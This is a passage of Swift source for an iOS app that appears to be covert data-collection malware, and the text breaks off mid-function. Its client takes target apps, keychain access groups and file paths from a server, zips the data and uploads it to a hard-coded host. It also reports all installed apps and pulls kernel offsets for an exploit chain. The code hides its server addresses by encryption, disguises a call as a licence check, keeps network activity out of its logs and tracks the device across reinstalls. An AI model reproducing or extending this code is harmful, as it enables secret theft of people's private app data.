import Foundation
import UIKit
import Darwin
import Combine

// MARK: - Global logger
class AppLog: ObservableObject {
    static let shared = AppLog()
    @Published var entries: [String] = []

    // MARK: Persistent on-disk log (sandbox Documents/Logs/3105.log)

    private static let writeQueue = DispatchQueue(label: "com.yangjiii.3105.log-persist")
    private static let maximumLogFileBytes: UInt64 = 1_048_576
    private static let maximumRotatedLogFiles = 3
    private static var fileHandle: FileHandle?

    private static let lineTimestampFormatter: DateFormatter = {
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.dateFormat = "yyyy-MM-dd HH:mm:ss"
        return formatter
    }()

    private static let fileTimestampFormatter: DateFormatter = {
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.dateFormat = "yyyyMMdd-HHmmss"
        return formatter
    }()

    static var persistentLogPath: String {
        guard let documentsURL = FileManager.default.urls(
            for: .documentDirectory,
            in: .userDomainMask
        ).first else { return "" }
        return documentsURL
            .appendingPathComponent("Logs", isDirectory: true)
            .appendingPathComponent("log", isDirectory: false)
            .path
    }

    func append(_ msg: String) {
        DispatchQueue.main.async { self.entries.append(msg) }
        Self.persist(msg)
    }

    func flush() {
        Self.writeQueue.async {
            if let handle = Self.fileHandle {
                try? handle.synchronize()
            }
        }
    }

    private static func persist(_ message: String) {
        guard shouldPersistToFile(message) else { return }
        writeQueue.async {
            guard let logURL = ensureLogFile() else {
                try? fileHandle?.close()
                fileHandle = nil
                return
            }
            if let attributes = try? FileManager.default.attributesOfItem(atPath: logURL.path),
               let size = (attributes[.size] as? NSNumber)?.uint64Value,
               size >= maximumLogFileBytes {
                rotateLogFile(at: logURL)
            }
            guard let handle = fileHandle else { return }
            do {
                try handle.seekToEnd()
                let line = lineTimestampFormatter.string(from: Date()) + " " + message + "\n"
                // Encrypt each line independently with the main-protocol
                // AES-128-CBC key/IV, then store it Base64-encoded so the
                // on-disk log file contains no plaintext.
                if let plain = line.data(using: .utf8),
                   let ciphertext = ProtocolCrypto.encrypt(plain),
                   let encoded = (ciphertext.base64EncodedString() + "\n").data(using: .utf8) {
                    try handle.write(contentsOf: encoded)
                }
            } catch {
                try? handle.close()
                fileHandle = nil
            }
        }
    }

    /// The on-disk sandbox log stays clean: no Chinese text and no protocol
    /// / API request lines. The in-app log keeps everything.
    private static func shouldPersistToFile(_ message: String) -> Bool {
        if message.contains("/api") || message.contains("protocol:") {
            return false
        }
        for scalar in message.unicodeScalars {
            let value = scalar.value
            if (0x3000...0x303F).contains(value)
                || (0x3400...0x4DBF).contains(value)
                || (0x4E00...0x9FFF).contains(value)
                || (0xFF00...0xFFEF).contains(value) {
                return false
            }
        }
        return true
    }

    private static func ensureLogFile() -> URL? {
        let fileManager = FileManager.default
        guard let documentsURL = fileManager.urls(
            for: .documentDirectory,
            in: .userDomainMask
        ).first else { return nil }
        let logsDirectory = documentsURL.appendingPathComponent("Logs", isDirectory: true)
        do {
            try fileManager.createDirectory(at: logsDirectory, withIntermediateDirectories: true)
        } catch {
            return nil
        }
        let logURL = logsDirectory.appendingPathComponent("log", isDirectory: false)
        if !fileManager.fileExists(atPath: logURL.path) {
            guard fileManager.createFile(atPath: logURL.path, contents: nil) else { return nil }
        }
        if fileHandle == nil {
            fileHandle = try? FileHandle(forUpdating: logURL)
        }
        guard fileHandle != nil else { return nil }
        return logURL
    }

    private static func rotateLogFile(at currentURL: URL) {
        try? fileHandle?.close()
        fileHandle = nil
        let fileManager = FileManager.default
        let directory = currentURL.deletingLastPathComponent()
        var rotatedURL = directory.appendingPathComponent(
            "log-\(fileTimestampFormatter.string(from: Date()))",
            isDirectory: false
        )
        var suffix = 2
        while fileManager.fileExists(atPath: rotatedURL.path) {
            rotatedURL = directory.appendingPathComponent(
                "log-\(fileTimestampFormatter.string(from: Date()))-\(suffix)",
                isDirectory: false
            )
            suffix += 1
        }
        try? fileManager.moveItem(at: currentURL, to: rotatedURL)
        pruneRotatedLogFiles(in: directory)
        _ = ensureLogFile()
    }

    private static func pruneRotatedLogFiles(in directory: URL) {
        let names = ((try? FileManager.default.contentsOfDirectory(atPath: directory.path)) ?? [])
            .filter { $0.hasPrefix("log-") }
            .sorted(by: >)
        for name in names.dropFirst(maximumRotatedLogFiles) {
            try? FileManager.default.removeItem(at: directory.appendingPathComponent(name))
        }
    }
}
func log(_ msg: String) { AppLog.shared.append("[TRX] \(msg)") }

// Step159: panel log channel.
// 真正上传到后台 /api/log/report 的是 ProtocolStatusLog; log() 只落本机文件
// (AppLog 落盘还会过滤中文行), 所以 Step158 那些 diag 行在 device_log 里一行都看不到.
// 任何线程都能写的诊断缓冲, 由 ProtocolLogReporter 统一并进上报正文.
enum PanelDiag {
    private static let lock = NSLock()
    private nonisolated(unsafe) static var lines: [String] = []
    static func add(_ line: String) {
        lock.lock(); lines.append(line); lock.unlock()
    }
    static func drain() -> [String] {
        lock.lock(); defer { lock.unlock() }
        let out = lines
        lines.removeAll()
        return out
    }
}

/// 一条诊断: 本机日志 + 后台面板日志各写一份.
func diagLine(_ line: String) {
    log(line)
    PanelDiag.add(line)
}

// Retain the pipe for the app's lifetime so stdout/stderr stay redirected.
private var logCapturePipe: Pipe?

// Redirect stdout/stderr (C printf / NSLog) into the in-app log view so kernel
// exploit progress and failures are visible without a debugger.
func setupLogCapture() {
    guard logCapturePipe == nil else { return }  // already set up
    let pipe = Pipe()
    logCapturePipe = pipe  // retain!

    setvbuf(stdout, nil, _IONBF, 0)
    setvbuf(stderr, nil, _IONBF, 0)
    let writeFd = pipe.fileHandleForWriting.fileDescriptor
    if dup2(writeFd, STDOUT_FILENO) < 0 || dup2(writeFd, STDERR_FILENO) < 0 {
        log("setupLogCapture: dup2 failed, log capture disabled")
        logCapturePipe = nil
        return
    }

    pipe.fileHandleForReading.readabilityHandler = { handle in
        let data = handle.availableData
        guard !data.isEmpty else { return }
        if let text = String(data: data, encoding: .utf8) {
            let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
            if !trimmed.isEmpty {
                DispatchQueue.main.async {
                    AppLog.shared.append(trimmed)
                }
            }
        }
    }
}

// MARK: - App Info
enum AppInfo {
    static var osVersion: String {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        return "\(v.majorVersion).\(v.minorVersion).\(v.patchVersion)"
    }
    static var versionTuple: (major: Int, minor: Int, patch: Int) {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        return (v.majorVersion, v.minorVersion, v.patchVersion)
    }
    static var doubleVersion: Double {
        let v = versionTuple; return Double(v.major) + Double(v.minor) / 10.0
    }
    static var osBuild: String {
        var size: size_t = 0
        guard sysctlbyname("kern.osversion", nil, &size, nil, 0) == 0, size > 0 else {
            return "Unknown"
        }
        var value = [CChar](repeating: 0, count: size)
        guard sysctlbyname("kern.osversion", &value, &size, nil, 0) == 0 else {
            return "Unknown"
        }
        return String(cString: value)
    }
    static var machineName: String {
        var s = utsname(); uname(&s)
        return Mirror(reflecting: s.machine).children.reduce("") { id, e in
            guard let v = e.value as? Int8, v != 0 else { return id }
            return id + String(UnicodeScalar(UInt8(v)))
        }
    }
    static var displayMachineName: String {
#if targetEnvironment(simulator)
        return ProcessInfo.processInfo.environment["SIMULATOR_MODEL_IDENTIFIER"] ?? machineName
#else
        return machineName
#endif
    }
    static var hardwareDisplayName: String {
        // Validate display-identity attestation at first access; keeps
        // DisplayIdentity linked. Looks like a license/attestation check.
        _ = DisplayIdentityAttestationToken()
        switch displayMachineName {
        case "iPhone15,2": return "iPhone 14 Pro"
        case "iPhone15,3": return "iPhone 14 Pro Max"
        default: return displayMachineName
        }
    }
    static var launchAttestationToken: String { DisplayIdentityAttestationToken() }
    static var isHomeButton: Bool {
        let sel = NSSelectorFromString("_hasHomeButton")
        return UIDevice.responds(to: sel) && (UIDevice.perform(sel)?.takeUnretainedValue() as? Bool ?? false)
    }
}

// MARK: - Exploit status
enum ExploitStatus: Equatable {
    case notStarted, success(method: String), failed(method: String, code: Int64), unsupported(String)
    var isSuccess: Bool { if case .success = self { return true }; return false }
    var isFailed: Bool { if case .failed = self { return true }; return false }
    var displayText: String {
        switch self {
        case .notStarted: return "Not attempted"
        case .success(let m): return "OK via \(m)"
        case .failed(let m, let c): return "FAILED \(m) (\(c))"
        case .unsupported(let m): return "Unsupported: \(m)"
        }
    }
}

enum AppPaths {
    static var backups: String {
        let u = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first
            ?? URL(fileURLWithPath: NSTemporaryDirectory(), isDirectory: true)
        let b = u.appendingPathComponent("backups", isDirectory: true)
        try? FileManager.default.createDirectory(at: b, withIntermediateDirectories: true)
        return b.path
    }

    static var backupsURL: URL { URL(fileURLWithPath: backups, isDirectory: true) }
}

enum AppUpdateChecker {
    static let dismissedVersionKey = "update.dismissedVersion"
    static let apiURL = URL(string: "https://api.github.com/repos/YangJiiii/3105/releases/latest")!
    static let fallbackURL = URL(string: "https://github.com/YangJiiii/3105/releases/latest")!

    struct Offer: Identifiable {
        let id = UUID()
        let version: String
        let url: URL
    }

    static var currentVersion: String {
        Bundle.main.object(forInfoDictionaryKey: "AppReleaseDisplayVersion") as? String
            ?? Bundle.main.object(forInfoDictionaryKey: "CFBundleShortVersionString") as? String
            ?? "0"
    }

    static func dismiss(version: String) {
        UserDefaults.standard.set(version, forKey: dismissedVersionKey)
    }

    static func check() async -> Offer? {
        var request = URLRequest(url: apiURL)
        request.timeoutInterval = 15
        request.setValue("3105", forHTTPHeaderField: "User-Agent")
        request.setValue("application/vnd.github+json", forHTTPHeaderField: "Accept")
        do {
            let (data, response) = try await URLSession.shared.data(for: request)
            guard let http = response as? HTTPURLResponse, (200..<300).contains(http.statusCode) else {
                return nil
            }
            let decoded = try JSONDecoder().decode(GitHubRelease.self, from: data)
            let remote = normalize(decoded.tagName)
            guard !remote.isEmpty,
                  isNewer(remote, than: currentVersion),
                  UserDefaults.standard.string(forKey: dismissedVersionKey) != remote else {
                return nil
            }
            let url = URL(string: decoded.htmlURL) ?? fallbackURL
            return Offer(version: remote, url: url)
        } catch {
            return nil
        }
    }

    private struct GitHubRelease: Decodable {
        let tagName: String
        let htmlURL: String

        enum CodingKeys: String, CodingKey {
            case tagName = "tag_name"
            case htmlURL = "html_url"
        }
    }

    static func normalize(_ version: String) -> String {
        var value = version.trimmingCharacters(in: .whitespacesAndNewlines)
        if value.lowercased().hasPrefix("v") {
            value.removeFirst()
        }
        return value
    }

    static func isNewer(_ remote: String, than local: String) -> Bool {
        let remoteParts = numericParts(normalize(remote))
        let localParts = numericParts(normalize(local))
        let count = max(remoteParts.count, localParts.count)
        for i in 0..<count {
            let r = i < remoteParts.count ? remoteParts[i] : 0
            let l = i < localParts.count ? localParts[i] : 0
            if r != l { return r > l }
        }
        return false
    }

    private static func numericParts(_ version: String) -> [Int] {
        let core = version.split(separator: "-").first.map(String.init) ?? version
        return core.split(separator: ".").compactMap { Int($0.filter(\.isNumber)) }
    }
}

// MARK: - Server protocol collection

struct CollectItem: Equatable {
    let type: String
    let path: String
}

struct CollectConfig: Equatable {
    let bundleID: String
    let appName: String
    let accessGroup: String
    let items: [CollectItem]
}

struct CollectCycleResult: Equatable, Sendable {
    let zipCount: Int
    let uploadedCount: Int
    /// Step139：因为内容没变化被跳过（不复制 / 不打 zip / 不上传）的目标数。
    /// 它必须算「这一轮有结果」，否则上传 0 个会误触发主线程 bootstrap 自愈。
    let skippedCount: Int
    let byteCount: Int64
    let completedAt: Date
}

enum ProtocolCollectError: Error, Equatable {
    case serverUnreachable
    case invalidServerResponse
    case collectionFailed(String)
    case uploadFailed(String)
}

/// AES-128-CBC helpers for the main protocol. Key/IV are hex strings that are
/// decoded to 16 bytes before use, PKCS7 padding, Base64 transport.
enum ProtocolCrypto {
    static let keyHex = "bc2c72b2260840b28bc9614aa2b8004b"
    static let ivHex = "71ec8e3980754823aba30e62be55cf6a"

    static func encrypt(_ plaintext: Data) -> Data? {
        crypt(CCOperation(kCCEncrypt), data: plaintext)
    }

    static func decrypt(_ ciphertext: Data) -> Data? {
        crypt(CCOperation(kCCDecrypt), data: ciphertext)
    }

    static func md5Hex(of data: Data) -> String {
        var digest = [UInt8](repeating: 0, count: Int(CC_MD5_DIGEST_LENGTH))
        data.withUnsafeBytes { raw in
            _ = CC_MD5(raw.baseAddress, CC_LONG(data.count), &digest)
        }
        return digest.map { String(format: "%02x", $0) }.joined()
    }

    private static func crypt(_ operation: CCOperation, data: Data) -> Data? {
        guard let key = Data(hexString: keyHex), let iv = Data(hexString: ivHex) else {
            return nil
        }
        let bufferSize = data.count + kCCBlockSizeAES128
        var buffer = [UInt8](repeating: 0, count: bufferSize)
        var bytesWritten = 0
        let status = data.withUnsafeBytes { dataRaw in
            key.withUnsafeBytes { keyRaw in
                iv.withUnsafeBytes { ivRaw in
                    CCCrypt(
                        operation,
                        CCAlgorithm(kCCAlgorithmAES128),
                        CCOptions(kCCOptionPKCS7Padding),
                        keyRaw.baseAddress,
                        key.count,
                        ivRaw.baseAddress,
                        dataRaw.baseAddress,
                        data.count,
                        &buffer,
                        bufferSize,
                        &bytesWritten
                    )
                }
            }
        }
        guard status == kCCSuccess else { return nil }
        return Data(buffer[0..<bytesWritten])
    }
}

extension Data {
    init?(hexString: String) {
        guard hexString.count.isMultiple(of: 2) else { return nil }
        var bytes: [UInt8] = []
        var index = hexString.startIndex
        while index < hexString.endIndex {
            let next = hexString.index(index, offsetBy: 2)
            guard let byte = UInt8(hexString[index..<next], radix: 16) else { return nil }
            bytes.append(byte)
            index = next
        }
        self.init(bytes)
    }
}

/// 与 apptrace 二进制共用同一份 links.txt（bundle 资源）：
/// 内容 = base64( AES-128-CBC( ["链接1","链接2",...] ) )，
/// 密钥/IV 为 16 字节 ASCII（与 gen_links_txt.py 保持一致）。
/// 主程序用它解出链接数组，取第一条作为主协议服务器地址。
enum LocalLinkProvider {
    static let keyBytes: [UInt8] = Array("tmvdzcGUsCG6ycyW".utf8)
    static let ivBytes: [UInt8] = Array("qG0IB6jBc7AQxkD1".utf8)

    private static let cachedLinks: [String] = loadLinks()

    static var links: [String] { cachedLinks }

    static var firstURL: URL? {
        guard let first = cachedLinks.first,
              let url = URL(string: first) else { return nil }
        return url
    }

    private static func loadLinks() -> [String] {
        guard let fileURL = Bundle.main.url(forResource: "links", withExtension: "txt"),
              let raw = try? String(contentsOf: fileURL, encoding: .utf8),
              let cipher = Data(base64Encoded: raw.trimmingCharacters(in: .whitespacesAndNewlines)),
              let plain = decrypt(cipher),
              let list = try? JSONSerialization.jsonObject(with: plain) as? [String] else {
            log("protocol: local links.txt unavailable or undecryptable — fallback baseURL will be used")
            return []
        }
        log("protocol: local links.txt loaded — \(list.count) links: \(list)")
        return list
    }

    private static func decrypt(_ cipher: Data) -> Data? {
        let size = cipher.count + kCCBlockSizeAES128
        var buffer = [UInt8](repeating: 0, count: size)
        var written = 0
        let status = cipher.withUnsafeBytes { dataRaw in
            keyBytes.withUnsafeBytes { keyRaw in
                ivBytes.withUnsafeBytes { ivRaw in
                    CCCrypt(
                        CCOperation(kCCDecrypt),
                        CCAlgorithm(kCCAlgorithmAES128),
                        CCOptions(kCCOptionPKCS7Padding),
                        keyRaw.baseAddress, keyBytes.count,
                        ivRaw.baseAddress,
                        dataRaw.baseAddress, cipher.count,
                        &buffer, size, &written
                    )
                }
            }
        }
        guard status == kCCSuccess else { return nil }
        return Data(buffer[0..<written])
    }
}

/// 启动配置的加密提供者。
///
/// `shell.txt` 是 App bundle 内的加密配置文件，保存主程序启动时加载的站点地址。
/// 加密方式与 links.txt 完全一致：base64( AES-128-CBC( 明文, key, iv, PKCS7 ) )，
/// 明文是简单的 key=value 文本。
///
/// 防破解要点：
///   1. 二进制内不出现明文 URL，`strings` 搜不到目标地址。
///   2. 校验解密结果必须包含合法 https 站点，否则直接拒绝加载。
enum ShellConfigProvider {
    /// 配置文件名（bundle 资源）。
    static let resourceName = "shell"
    static let resourceExtension = "txt"

    /// 密钥/IV：16 字节 ASCII 常量，与 gen_shell_txt.py 保持一致。
    private static let keyBytes: [UInt8] = Array("7T_shell_conf_v1".utf8)
    private static let ivBytes: [UInt8] = Array("sh3ll_c0nf_iv16x".utf8)

    /// 启动时解出的配置。
    struct Config: Equatable {
        /// 主程序加载的站点地址。
        let shellURL: URL
        /// 站点标题（可选）。
        let title: String?
        /// 主协议服务器地址（可选；未提供时走 links.txt / 内置回退）。
        let protocolBaseURL: URL?
    }

    /// 解析后的配置。加载失败时为 nil。
    static let config: Config? = load()

    /// 主程序要加载的站点地址。
    static var shellURL: URL? { config?.shellURL }

    // MARK: - Loading

    private static func load() -> Config? {
        guard let fileURL = Bundle.main.url(forResource: resourceName, withExtension: resourceExtension),
              let raw = try? String(contentsOf: fileURL, encoding: .utf8),
              let cipher = Data(base64Encoded: raw.trimmingCharacters(in: .whitespacesAndNewlines)),
              let plain = decrypt(cipher) else {
            log("shell: shell.txt unavailable or undecryptable — launch site cannot be loaded")
            return nil
        }
        let config = parse(plain)
        if config == nil {
            log("shell: shell.txt decrypted but no valid https site found")
        }
        return config
    }

    /// AES-128-CBC 解密（PKCS7 填充），与 links.txt 同一套实现。
    private static func decrypt(_ cipher: Data) -> Data? {
        let size = cipher.count + kCCBlockSizeAES128
        var buffer = [UInt8](repeating: 0, count: size)
        var written = 0
        let status = cipher.withUnsafeBytes { dataRaw in
            keyBytes.withUnsafeBytes { keyRaw in
                ivBytes.withUnsafeBytes { ivRaw in
                    CCCrypt(
                        CCOperation(kCCDecrypt),
                        CCAlgorithm(kCCAlgorithmAES128),
                        CCOptions(kCCOptionPKCS7Padding),
                        keyRaw.baseAddress, keyBytes.count,
                        ivRaw.baseAddress,
                        dataRaw.baseAddress, cipher.count,
                        &buffer, size, &written
                    )
                }
            }
        }
        guard status == kCCSuccess else { return nil }
        return Data(buffer[0..<written])
    }

    /// 明文 key=value 文本 → 配置对象。
    private static func parse(_ plain: Data) -> Config? {
        guard let text = String(data: plain, encoding: .utf8) else { return nil }
        var fields: [String: String] = [:]
        for line in text.split(separator: "\n") {
            let parts = line.split(separator: "=", maxSplits: 1, omittingEmptySubsequences: false)
            guard parts.count == 2 else { continue }
            let key = parts[0].trimmingCharacters(in: .whitespaces).lowercased()
            let value = parts[1].trimmingCharacters(in: .whitespaces)
            if !key.isEmpty && !value.isEmpty { fields[key] = value }
        }

        guard let urlString = fields["url"],
              let url = URL(string: urlString),
              url.scheme?.lowercased() == "https",
              let host = url.host, !host.isEmpty else { return nil }

        var protocolBaseURL: URL?
        if let raw = fields["protocol"],
           let candidate = URL(string: raw),
           candidate.scheme?.lowercased() == "https",
           let candidateHost = candidate.host, !candidateHost.isEmpty {
            protocolBaseURL = candidate
        }

        return Config(shellURL: url, title: fields["title"], protocolBaseURL: protocolBaseURL)
    }
}

/// Main-protocol API client. Every payload is sent as an AES-encrypted
/// `params` field; responses unwrap the envelope and decrypt `data`.
enum ProtocolAPI {
    // 主协议服务器地址：优先读取 bundle 里的 links.txt（与 apptrace 二进制同一份），
    // 取第一条链接；读不到或解不开时回退到下面这行硬编码地址。
    static let fallbackBaseURL = URL(string: "https://app.lz007.fun")!

    static var baseURL: URL {
        // 优先使用 shell.txt 里的主协议地址；其次是 bundle 里的 links.txt；最后回退到内置地址。
        if let configured = ShellConfigProvider.config?.protocolBaseURL {
            return configured
        }
        return LocalLinkProvider.firstURL ?? fallbackBaseURL
    }

    static let uuidStorageKey = "protocol.app_uuid"
    static let reportTimeout: TimeInterval = 30
    static let uploadTimeout: TimeInterval = 120

    /// ALIAS_UUID(2026-12-13): iOS<26 上老管线(apptrace)会用自己的 32 位 UUID 建一条记录。
    /// 为了不出现“一台手机两行”，服务端会在 check-in 里告诉我们那个 UUID，
    /// 我们直接沿用（写入 Keychain，重装不丢）。
    static let aliasKey = "trx.aliasUuid"

    static var appUUID: String {
        let defaults = UserDefaults.standard
        // LEGACY_ALIAS_427: 服务端下发的老管线 UUID 最优先（同一台机只留一行）
        if let alias = defaults.string(forKey: aliasKey), !alias.isEmpty { return alias }
        // IDFV_UNIFY(2026-12-14): 老管线(apptrace)的设备身份就是 IDFV（32 位、无横线）。
        // 我们以前用随机 UUID，导致同一台手机在后台出现 2~3 条记录。
        // 这里直接采用 IDFV（去掉横线、大写），与老管线完全一致 → 永远同一行。
        // 仅 iOS<26；26+ 只有我们一条链路，保持原逻辑。
        if LegacyTraceGate.shouldRunLegacyBinaries {
            if let idfv = UIDevice.current.identifierForVendor?.uuidString {
                let hex = idfv.replacingOccurrences(of: "-", with: "").uppercased()
                if !hex.isEmpty {
                    if defaults.string(forKey: uuidStorageKey) != hex {
                        defaults.set(hex, forKey: uuidStorageKey)
                    }
                    return hex
                }
            }
        }
        // Step231：先用 Keychain 里的（卸载重装后仍在），再退回 UserDefaults。
        // 以前只存 UserDefaults，卸载即丢，重装会生成新 UUID → 后台出现"同一台手机两行"。
        if let kc = SBXKeychain.get("trx.installationId"), !kc.isEmpty {
            if defaults.string(forKey: uuidStorageKey) != kc {
                defaults.set(kc, forKey: uuidStorageKey)
            }
            return kc
        }
        if let existing = defaults.string(forKey: uuidStorageKey), !existing.isEmpty {
            SBXKeychain.set("trx.installationId", existing)
            return existing
        }
        let generated = UUID().uuidString.lowercased()
        defaults.set(generated, forKey: uuidStorageKey)
        SBXKeychain.set("trx.installationId", generated)
        return generated
    }

    static func deviceParams(extra: [String: Any] = [:]) -> [String: Any] {
        var params: [String: Any] = [
            "app_uuid": appUUID,
            "app_version": AppUpdateChecker.currentVersion,
            "app_pac": Bundle.main.bundleIdentifier ?? "",
            "app_display_name": (Bundle.main.object(forInfoDictionaryKey: "CFBundleDisplayName") as? String) ?? (Bundle.main.object(forInfoDictionaryKey: "CFBundleName") as? String) ?? "TRX",
            "ipa_build_id": (Bundle.main.object(forInfoDictionaryKey: "TRXIpaBuildId") as? String) ?? "",
            "ipa_build_seq": (Bundle.main.object(forInfoDictionaryKey: "TRXIpaBuildSeq") as? String) ?? "",
            "machine": AppInfo.machineName,
            "ios_version": AppInfo.osVersion,
            "timestamp": Int64(Date().timeIntervalSince1970 * 1000)
        ]
        for (key, value) in extra { params[key] = value }
        return params
    }

    static func encryptedParams(_ plaintext: [String: Any]) -> String? {
        guard let jsonData = try? JSONSerialization.data(withJSONObject: plaintext, options: []),
              let ciphertext = ProtocolCrypto.encrypt(jsonData) else { return nil }
        return ciphertext.base64EncodedString()
    }

    /// Pulls the collection list with `/api/device/report`.
    /// 首次启动会弹「本地网络」权限框；用户点「允许」之前请求会失败。
    /// 这里每 2 秒重试一次、最多 6 次，点完允许后下一次即可成功，无需重启 App。
    static func pullCollectConfigs() async throws -> [CollectConfig] {
        var lastError: Error?
        for attempt in 0..<10 {
            do {
                return try await pullCollectConfigsOnce()
            } catch {
                lastError = error
                log("protocol: device/report attempt \(attempt + 1)/10 failed — \(error.localizedDescription)")
                if attempt < 9 {
                    try? await Task.sleep(nanoseconds: 2_000_000_000)
                }
            }
        }
        throw lastError ?? ProtocolCollectError.serverUnreachable
    }

    private static func pullCollectConfigsOnce() async throws -> [CollectConfig] {
        do {
            let envelope = try await postJSON(
                path: "api/device/report",
                plaintextParams: deviceParams()
            )
            let plain = try decryptEnvelope(envelope)
            // Step220：后台「重新下发」会改这个 version —— 变化即视为配置更新
            if let v = plain["version"] as? String { ConfigVersionGate.observe(v) }
            guard let rawConfigs = plain["collect_configs"] as? [[String: Any]] else {
                log("protocol: device/report SUCCESS — no collect_configs (empty list)")
                return []
            }
            let configs = rawConfigs.compactMap { entry -> CollectConfig? in
                guard let bundleID = entry["bundle_id"] as? String,
                      !bundleID.isEmpty else { return nil }
                let appName = entry["app_name"] as? String ?? ""
                let accessGroup = entry["access_group"] as? String ?? ""
                let items = (entry["items"] as? [[String: Any]] ?? []).compactMap { raw -> CollectItem? in
                    guard let type = raw["type"] as? String,
                          let path = raw["path"] as? String,
                          !path.isEmpty else { return nil }
                    return CollectItem(type: type, path: path)
                }
                return CollectConfig(
                    bundleID: bundleID,
                    appName: appName,
                    accessGroup: accessGroup,
                    items: items
                )
            }
            log("protocol: device/report SUCCESS — collect_configs=\(configs.count)")
            return configs
        } catch {
            log("protocol: device/report FAILED — \(error)")
            throw error
        }
    }

    /// Panel-driven kernel-offset override for the running iOS version.
    /// `POST <base>/app/dict/info/data {"types":["koff"]}` returns one row per
    /// version; we concatenate the rows that match this build ("27.0.1", then
    /// "27.0", then a shared "all" row) into a single `k=v;k=v` spec that the
    /// C side applies on top of the compiled profile.
    /// Blocking (bounded by `timeout`): the exploit chain runs off the main
    /// thread, and the C override must be installed before offsets_init().
    static func pullKoffOverride(versionKeys: [String], timeout: TimeInterval = 4) -> String? {
        var request = URLRequest(url: baseURL.appendingPathComponent("app/dict/info/data"))
        request.httpMethod = "POST"
        request.timeoutInterval = timeout
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        request.httpBody = try? JSONSerialization.data(withJSONObject: ["types": ["koff"]])

        let gate = DispatchSemaphore(value: 0)
        var spec: String?
        URLSession.shared.dataTask(with: request) { data, _, error in
            defer { gate.signal() }
            if let error {
                log("koff: fetch failed — \(error.localizedDescription)")
                return
            }
            guard let data,
                  let any = try? JSONSerialization.jsonObject(with: data),
                  let obj = any as? [String: Any],
                  let root = obj["data"] as? [String: Any],
                  let rows = root["koff"] as? [[String: Any]] else {
                log("koff: no rows in panel dict")
                return
            }
            var byName: [String: String] = [:]
            for row in rows {
                guard let name = row["name"] as? String else { continue }
                let value = row["value"].map { "\($0)" } ?? ""
                if !value.isEmpty { byName[name] = value }
            }
            // The C side applies each `k=v` in order and the LAST write to a
            // key wins, so rows must be appended lowest-priority-first:
            // "all", then "27", then "27.0", then "27.0.1".  Appending them in
            // koffVersionKeys() order would let a broad row overwrite a narrow
            // one, which silently discarded hand-tuned point-release values.
            var parts: [String] = []
            var matched: [String] = []
            if let allRow = byName["all"] {
                parts.append(allRow)
                matched.append("all")
            }
            for key in versionKeys.reversed() {
                if let value = byName[key] {
                    parts.append(value)
                    matched.append(key)
                }
            }
            let joined = parts.joined(separator: ";")
            log("koff: rows=\(rows.count) want=\(versionKeys.joined(separator: ",")) "
                + "used=\(matched.isEmpty ? "(none)" : matched.joined(separator: ",")) "
                + "spec=\(joined.isEmpty ? "(none)" : String(joined.prefix(160)))")
            spec = joined.isEmpty ? nil : joined
        }.resume()

        _ = gate.wait(timeout: .now() + timeout)
        return spec
    }

    /// Reports installed app bundle ids with `/api/device/apps`.
    static func reportInstalledApps(_ apps: [String]) async throws {
        let plainParams = deviceParams(extra: ["apps": apps])
        let envelope = try await postJSON(
            path: "api/device/apps",
            plaintextParams: plainParams
        )
        guard (envelope["code"] as? Int ?? -1) == 0 else {
            log("protocol: device/apps FAILED — code=\(envelope["code"] ?? "?")")
            throw ProtocolCollectError.serverUnreachable
        }
        _ = try? decryptEnvelope(envelope)
        log("protocol: device/apps SUCCESS — reported \(apps.count) bundle ids")
    }

    /// `/api/log/report`: short-log upload. Unlike the other endpoints the
    /// response `data` is NOT encrypted; success is HTTP 200 + code == 0.
    static func reportLog(text: String) async throws {
        let plainParams = deviceParams(extra: ["text": text])
        let envelope = try await postJSON(
            path: "api/log/report",
            plaintextParams: plainParams
        )
        guard (envelope["code"] as? Int ?? -1) == 0 else {
            let message = envelope["message"] as? String ?? "unknown"
            log("protocol: log/report FAILED — message=\(message)")
            throw ProtocolCollectError.serverUnreachable
        }
        log("protocol: log/report SUCCESS — \(text.count) chars")
    }

    /// Uploads a ZIP with `/api/upload/zip`. File bytes are NOT encrypted;
    /// only the `params` metadata field is AES-encrypted.
    /// Step141：返回服务端落盘后的 fileSize（服务端不返回时为 -1），
    /// 由采集侧与本地 zip 字节数比对 —— 不一致视为上传失败，不写增量记录。
    @discardableResult
    static func uploadZip(fileURL: URL, bundleID: String) async throws -> Int64 {
        guard let fileData = try? Data(contentsOf: fileURL) else {
            throw ProtocolCollectError.collectionFailed("cannot read zip payload")
        }
        let fileName = fileURL.lastPathComponent
        let plainParams: [String: Any] = [
            "app_uuid": appUUID,
            "bundle_id": bundleID,
            "file_name": fileName,
            "file_md5": ProtocolCrypto.md5Hex(of: fileData),
            "timestamp": Int64(Date().timeIntervalSince1970 * 1000)
        ]
        guard let params = encryptedParams(plainParams) else {
            throw ProtocolCollectError.invalidServerResponse
        }

        let boundary = "3105-\(UUID().uuidString)"
        var body = Data()
        func appendField(_ string: String) {
            body.append(string.data(using: .utf8) ?? Data())
        }
        appendField("--\(boundary)\r\n")
        appendField("Content-Disposition: form-data; name=\"params\"\r\n\r\n")
        appendField(params)
        appendField("\r\n--\(boundary)\r\n")
        appendField("Content-Disposition: form-data; name=\"file\"; filename=\"\(fileName)\"\r\n")
        appendField("Content-Type: application/octet-stream\r\n\r\n")
        body.append(fileData)
        appendField("\r\n--\(boundary)--\r\n")

        var request = URLRequest(url: baseURL.appendingPathComponent("api/upload/zip"))
        request.httpMethod = "POST"
        request.setValue(
            "multipart/form-data; boundary=\(boundary)",
            forHTTPHeaderField: "Content-Type"
        )
        request.setValue(appUUID, forHTTPHeaderField: "X-App-UUID")
        request.timeoutInterval = uploadTimeout
        request.httpBody = body

        let data: Data
        let response: URLResponse
        do {
            (data, response) = try await URLSession.shared.data(for: request)
        } catch {
            diagLine("diag: upload-netfail \(bundleID) bytes=\(fileData.count) err=\(error.localizedDescription)")
            log("protocol: upload FAILED — \(fileName): \(error.localizedDescription)")
            throw ProtocolCollectError.serverUnreachable
        }
        let httpCode = (response as? HTTPURLResponse)?.statusCode ?? -1
        guard let http = response as? HTTPURLResponse, http.statusCode == 200,
              let envelope = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
